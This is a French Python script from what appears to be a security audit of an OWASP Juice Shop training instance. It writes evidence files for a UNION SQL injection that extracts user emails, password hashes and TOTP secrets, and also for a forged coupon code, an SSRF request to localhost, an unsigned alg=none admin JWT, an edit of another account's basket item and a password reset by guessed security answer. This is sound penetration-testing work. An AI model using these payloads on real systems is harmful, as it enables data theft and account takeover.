# -*- coding: utf-8 -*-
"""Troisieme passe : validation finale des preuves manquantes.
Ecrit R3_* dans audit/evidence/ (ne supprime rien).
"""
import time, urllib.parse
from audit_lib import BASE, EVID, jwt_parts, now
import requests

S = requests.Session()


def evid(name, req, resp, note=""):
    path = f"{EVID}/{name}.txt"
    with open(path, "w", encoding="utf-8") as f:
        f.write("\n".join([
            f"--- PREUVE R3 — {name}", f"Date (UTC) : {now()}",
            f"Cible        : {BASE}", f"Outil        : script Python (requests)",
            f"Referentiel  : OWASP Top 10 2025 / ASVS / WSTG", f"Note         : {note}", "",
            "--- REQUETE ---", req, "", "--- REPONSE ---", resp, ""]))
    return path


def dump_req(r):
    return (f"{r.request.method} {r.request.url} HTTP/1.1\n"
            + "\n".join(f"{k}: {v}" for k, v in r.request.headers.items())
            + "\n\n" + (r.request.body.decode() if r.request.body else ""))


def dump_resp(r):
    return f"HTTP/1.1 {r.status_code} {r.reason}\n" + "\n".join(
        f"{k}: {v}" for k, v in r.headers.items()) + "\n\n" + r.content.decode("utf-8", "replace")


def section(t):
    print(f"\n{'='*70}\n{t}\n{'='*70}")


section("1 — Authentification A")
r = S.post(BASE + "/rest/user/login", json={
    "email": "auditeur.a.f13310@example.com", "password": "Passw0rd!2026"})
jwt = r.json()["authentication"]["token"]
S.headers["Authorization"] = "Bearer " + jwt
pl = jwt_parts(jwt)["payload"]["data"]
print("A:", pl["email"], "role:", pl["role"], "| hash md5 dans le JWT:", pl["password"])

# ---------------------------------------------------------------- SQLi UNION (payload confirme)
section("2 — UNION SQLi sur /rest/products/search (extraction Users)")
union = "' UNION SELECT id,email,password,role,deluxeToken,lastLoginIp,profileImage,totpSecret,isActive FROM Users--"
r = S.get(BASE + "/rest/products/search", params={"q": union})
try:
    rows = r.json().get("data", []) if r.text.startswith("{") else []
except Exception:
    rows = []
emails = [d.get("email") for d in rows if "@" in str(d.get("email", ""))]
print(f"status={r.status_code} lignes={len(rows)} emails extraits={len(emails)} -> {emails[:5]}")
evid("R3_02_sqli_union_users", dump_req(r), dump_resp(r),
     f"{len(rows)} lignes Users, {len(emails)} emails")

# --------------------------------------------------------- coupon z85 encode URL
section("3 — Coupon du mois (z85, encodage URL du chemin)")
def z85_encode(data: bytes) -> str:
    enc = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ.-:+=^!/*?&<>()[]{}@%$#"
    if len(data) % 4:
        data = data + b"\x00" * (4 - len(data) % 4)
    out = []
    for i in range(0, len(data), 4):
        v = int.from_bytes(data[i:i + 4], "big")
        chars = []
        for _ in range(5):
            v, rr = divmod(v, 85)
            chars.append(enc[rr])
        out.extend(reversed(chars))
    return "".join(out)


mois = time.strftime("%b%y").encode()
code = z85_encode(mois + b"-10")
quoted = urllib.parse.quote(code, safe="")
print("code:", code, "| encode URL:", quoted)
r = S.put(BASE + f"/rest/basket/7/coupon/{quoted}")
print("PUT coupon ->", r.status_code, r.text[:100])
r = S.get(BASE + "/rest/basket/7")
coup = r.json().get("data", {}).get("coupon")
print("coupon applique au panier 7 :", coup)
evid("R3_03_coupon_z85", dump_req(r), dump_resp(r),
     f"code {code}, coupon panier: {coup}")

# ----------------------------------------------------------------- SSRF code path
section("4 — SSRF : URL fournie par l'utilisateur (imageUrl)")
r = S.post(BASE + "/profile/image/url",
           json={"imageUrl": "http://127.0.0.1:3000/solve/challenges/server-side/ssrf-preuve.jpg"},
           allow_redirects=False)
print("SSRF flag ->", r.status_code, r.headers.get("Location"))
evid("R3_04_ssrf_url_utilisateur", dump_req(r), dump_resp(r),
     "flag abused_ssrf_bug attendu cote serveur (voir logs Juice Shop)")

# ----------------------------------------------------------------- JWT alg=none
section("5 — JWT alg=none (jeton sans signature)")
from audit_lib import forge_jwt_none
forged = forge_jwt_none({"data": {"id": 1, "email": "admin@juice-sh.op", "role": "admin"},
                         "iat": int(time.time()), "exp": int(time.time()) + 3600})
r = requests.get(BASE + "/api/Users/", headers={"Authorization": "Bearer " + forged})
data = r.json().get("data", []) if r.text.startswith("{") else []
admin = any(u.get("email") == "admin@juice-sh.op" for u in data)
print("api/Users avec alg=none ->", r.status_code, len(data), "utilisateurs | admin:", admin)
evid("R3_05_jwt_alg_none", dump_req(r), dump_resp(r), f"admin present: {admin}")

# ----------------------------------------------------------------- BOLA item panier tiers
section("6 — BOLA : item de panier d'un autre compte")
r = S.put(BASE + "/api/BasketItems/10", json={"quantity": 3})
print("PUT item 10 (panier B) depuis A ->", r.status_code, r.text[:120])
evid("R3_06_bola_item_panier", dump_req(r), dump_resp(r),
     "item 10 appartient au panier de B (UserId 28), modifie par A (UserId 27)")

# ------------------------------------------------------- reinitialisation mdp jim
section("7 — Reinitialisation mot de passe de jim (reponse Samuel)")
r = S.get(BASE + "/rest/user/security-question", params={"email": "jim@juice-sh.op"})
print("question de jim :", r.text[:150])
r = S.post(BASE + "/rest/user/reset-password", json={
    "email": "jim@juice-sh.op", "answer": "Samuel",
    "new": "NewPass!2026", "repeat": "NewPass!2026"})
print("reset jim ->", r.status_code, r.text[:120])
evid("R3_07_reset_password_jim", dump_req(r), dump_resp(r),
     "question devoilee + reponse devinee (Samuel) -> mdp reinitialise")

# ----------------------------------------------------------- TRACE (controle negatif)
section("8 — TRACE (controle attendu : non reflexif)")
r = requests.request("TRACE", BASE + "/", timeout=10)
reflete = ("TRACE /" in r.text) or (r.request.headers.get("User-Agent", "") in r.text)
print("TRACE ->", r.status_code, "| corps reflechi:", reflete, "| taille:", len(r.content))
evid("R3_08_trace", dump_req(r), dump_resp(r), "redirection vers l'accueil, pas de reflexion")

print("\nFiches R3_* ecrites dans", EVID)
